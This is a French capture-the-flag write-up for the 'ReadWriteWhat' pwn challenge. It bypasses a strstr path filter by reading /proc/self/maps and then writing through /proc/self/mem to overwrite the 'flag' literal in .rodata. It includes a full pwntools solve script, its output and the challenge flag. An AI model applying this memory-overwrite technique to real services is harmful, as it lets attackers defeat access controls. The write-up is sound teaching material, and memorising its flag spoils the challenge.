# ReadWriteWhat — Pwn

ReadWriteWhat est un challenge pwn (id 76, dynamic) dont le service tourne sur `nc pwn-readwritewhat.challenges.bsides.shellmates.club 11411`. On nous fournit `dist.zip` contenant le source `main.c` et le binaire `chall`. L'énoncé est très court : « A tiny file editor. View any file, edit any file. Except the flag, of course. The flag is in `flag.txt`. » Le flag final est `shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}`.

## Un éditeur de fichiers qui filtre le mot « flag »

Le programme est un petit éditeur de fichiers en ligne de commande avec trois options : `1. View a file`, `2. Edit a file`, `3. Quit`. L'objectif est de lire `flag.txt`, mais une protection bloque tout chemin contenant `flag`. La fonction d'ouverture est la suivante :

```c
static int open_file(int flags) {
    char path[128];
    read_line("Path: ", path, sizeof(path));
    if (strstr(path, "flag")) {
        puts("Nope, not that one.");
        return -1;
    }
    int fd = open(path, flags);
    if (fd < 0) puts("Can't open it.");
    return fd;
}
```

Le filtre est un simple `strstr(path, "flag")`. Il n'interdit ni les fichiers spéciaux de `/proc`, ni la modification de la mémoire du processus lui-même. Les deux autres fonctions s'appuient sur les primitives classiques :

- `view_file()` ouvre en `O_RDONLY`, se déplace avec `lseek(fd, off, SEEK_SET)`, lit `size` octets avec `read` puis affiche le contenu ;
- `edit_file()` ouvre en `O_WRONLY`, lit un offset et des données en hexadécimal, puis écrit avec `write(fd, data, n)` à cet offset.

Le binaire est PIE, avec canary et Full RELRO, mais cela n'a aucune importance ici : ce n'est pas un challenge de ROP. La seule chose qui compte est l'emplacement de la chaîne littérale `"flag"` utilisée par le filtre :

```text
$ strings -t x chall | grep -i flag
2014 flag

$ readelf -S chall | grep rodata
[18] .rodata  PROGBITS  0000000000002000 ...
```

La chaîne se trouve donc dans `.rodata`, à l'offset `0x2014` dans le binaire. Comme le binaire est PIE, son adresse en mémoire vaut `base_PIE + 0x2014`.

![Ghidra — décompilation de main() pour ReadWriteWhat](img/bsides/ghidra-readwritewhat.png)

*Capture Ghidra : le menu de l'éditeur de fichiers et la gestion des chemins autorisés.*

## Lire sa propre mémoire avec /proc/self/maps

L'idée est de combiner deux fichiers spéciaux de Linux. Le premier, `/proc/self/maps`, est lisible via le menu `View` et liste les régions mémoire du processus avec leur adresse de base et le chemin du binaire. Le second, `/proc/self/mem`, est inscriptible via le menu `Edit` en `O_WRONLY` et expose toute la mémoire du processus courant. Écrire dedans permet de modifier les octets du processus, y compris dans une zone normalement marquée en lecture seule comme `.rodata`, car le noyau utilise `FOLL_FORCE` pour `/proc/self/mem` sur les pages privées du processus.

Le plan se déroule donc en trois temps :

1. lire `/proc/self/maps` pour retrouver la base PIE de `chall` ;
2. calculer `target = base + 0x2014` ;
3. éditer `/proc/self/mem` à l'offset `target` avec les octets `xxxx` (`78787878` en hexadécimal).

À partir de là, `strstr(path, "flag")` ne trouve plus rien puisque le littéral en mémoire est devenu `"xxxx"`. On peut alors ouvrir `flag.txt` avec `View` et lire le flag. Le processus n'a besoin d'aucun droit particulier pour écrire dans sa propre mémoire via `/proc/self/mem`, ce que rappelle d'ailleurs le texte du flag.

## Lire les mappings pour trouver la base PIE

La première étape consiste à consommer le prompt du menu puis à demander l'affichage de `/proc/self/maps` en offset 0 sur 4096 octets :

```python
p.recvuntil(b'> ')
p.sendline(b'1')                # View a file
p.recvuntil(b'Path: ');  p.sendline(b'/proc/self/maps')
p.recvuntil(b'Offset: '); p.sendline(b'0')
p.recvuntil(b'Size: ');  p.sendline(b'4096')
maps = p.recvuntil(b'\n--- end ---')
```

On cherche ensuite la ligne du binaire :

```python
m = re.search(rb'^([0-9a-f]+)-[0-9a-f]+ r--p 00000000 .*?/chall\s*$', maps, re.M)
base = int(m.group(1), 16)
```

En local, la sortie ressemble à ceci :

```text
555f21ba7000-555f21ba8000 r--p 00000000 ... /tmp/.../chall
555f21ba8000-555f21ba9000 r-xp 00001000 ... /tmp/.../chall
...
```

La première ligne `r--p 00000000` correspond au chargement du binaire à l'offset 0 : sa première adresse est donc la base PIE.

## Écraser le filtre dans .rodata

Une fois `target = base + 0x2014` calculé, on passe par le menu `Edit` pour ouvrir `/proc/self/mem` et écrire à cet offset :

```python
target = base + 0x2014
p.recvuntil(b'\n')
p.recvuntil(b'> ')
p.sendline(b'2')                # Edit a file
p.recvuntil(b'Path: ');  p.sendline(b'/proc/self/mem')
p.recvuntil(b'Offset: '); p.sendline(str(target).encode())
p.recvuntil(b'Data (hex): '); p.sendline(b'78787878')  # "xxxx"
# -> Wrote 4 bytes.
```

Le menu `Edit` attend des octets en hexadécimal : la chaîne `78787878` est donc interprétée comme quatre octets `0x78`, soit `"xxxx"` en ASCII. Après cette écriture, le filtre utilise un `"xxxx"` en mémoire et aucun chemin ne contient cette sous-chaîne : `"flag"` n'est plus bloqué.

## Le script d'exploitation

Le script complet se trouve dans `challenges/pwn/readwritewhat/solve.py`. Il accepte l'argument `local` pour lancer le binaire local, sinon il se connecte au service distant. Il consomme les prompts entre chaque action pour rester synchronisé avec le menu, ce qui est indispensable puisque le programme réaffiche plusieurs lignes après chaque opération.

```python
#!/usr/bin/env python3
"""
ReadWriteWhat (pwn, id 76) — Shellmates BSides Algiers 2k26

Le programme est un editeur de fichiers : "View any file, edit any file",
mais open_file() refuse tout chemin contenant la sous-chaine "flag" (strstr).
Le binaire est PIE mais on peut lire /proc/self/maps pour retrouver sa base.
La chaine litterale "flag" utilisee par strstr se trouve dans .rodata a
l'offset 0x2014. On ouvre /proc/self/mem en ecriture et on remplace ces
4 octets par "xxxx" : le filtre ne matche plus, puis on view flag.txt.
"""
from pwn import *
import sys, os, re

context.log_level = 'info'
os.chdir(os.path.dirname(os.path.abspath(__file__)))

HOST = "pwn-readwritewhat.challenges.bsides.shellmates.club"
PORT = 11411

def main():
    local = len(sys.argv) > 1 and sys.argv[1] == "local"
    p = process('./chall') if local else remote(HOST, PORT)

    def menu():
        p.recvuntil(b'> ')

    # 1. Lire /proc/self/maps pour trouver la base PIE du binaire
    menu()
    p.sendline(b'1')
    p.recvuntil(b'Path: ');  p.sendline(b'/proc/self/maps')
    p.recvuntil(b'Offset: '); p.sendline(b'0')
    p.recvuntil(b'Size: ');  p.sendline(b'4096')
    maps = p.recvuntil(b'\n--- end ---')
    m = re.search(rb'^([0-9a-f]+)-[0-9a-f]+ r--p 00000000 .*?/chall\s*$', maps, re.M)
    if not m:
        log.error("Base PIE introuvable dans /proc/self/maps")
        print(maps.decode(errors='replace'))
        sys.exit(1)
    base = int(m.group(1), 16)
    log.success(f"Base PIE: {hex(base)}")

    # 2. Ecrire "xxxx" par-dessus le litteral "flag" dans .rodata (base + 0x2014)
    target = base + 0x2014
    p.recvuntil(b'\n')
    menu()
    p.sendline(b'2')
    p.recvuntil(b'Path: ');  p.sendline(b'/proc/self/mem')
    p.recvuntil(b'Offset: '); p.sendline(str(target).encode())
    p.recvuntil(b'Data (hex): '); p.sendline(b'78787878')  # "xxxx"
    log.info(p.recvuntil(b'\n'))

    # 3. Lire flag.txt : le filtre strstr(path, "flag") ne matche plus
    menu()
    p.sendline(b'1')
    p.recvuntil(b'Path: ');  p.sendline(b'flag.txt')
    p.recvuntil(b'Offset: '); p.sendline(b'0')
    p.recvuntil(b'Size: ');  p.sendline(b'200')
    out = p.recvuntil(b'--- end ---')
    print(out.decode(errors='replace'))
    m = re.search(rb'shellmates\{[^}]+\}', out)
    if m:
        print("FLAG:", m.group().decode())
    p.close()

if __name__ == "__main__":
    main()
```

## Lire flag.txt et confirmer le flag

Une fois le filtre neutralisé, il ne reste qu'à rouvrir le menu `View` et demander `flag.txt` :

```python
p.recvuntil(b'> ')
p.sendline(b'1')                # View a file
p.recvuntil(b'Path: ');  p.sendline(b'flag.txt')
p.recvuntil(b'Offset: '); p.sendline(b'0')
p.recvuntil(b'Size: ');  p.sendline(b'200')
out = p.recvuntil(b'--- end ---')
```

La sortie contre le service distant confirme le bon déroulement :

```text
[+] Base PIE: 0x5576dcf30000
[*] Wrote 4 bytes.
--- 56 bytes ---
shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}

--- end ---
FLAG: shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}
```

Deux petites choses valent la peine d'être gardées en tête pendant l'écriture du script : le binaire étant PIE, l'adresse de `"flag"` n'est pas `0x2014` mais `base + 0x2014`, et sans `/proc/self/maps` l'écriture tomberait à côté. Par ailleurs, il ne faut pas oublier de consommer la sortie jusqu'au prompt `> ` entre deux actions, sinon un `sendline` trop tôt désynchronise l'exploit. Enfin, les contournements naïfs du type `./fla%67.txt` ou `fla?.txt` ne marchent pas ici : `open` ne fait ni expansion de shell ni wildcard, le noyau attend le nom exact. C'est bien le filtre en mémoire qu'il faut modifier.

## Le flag

```text
shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}
```
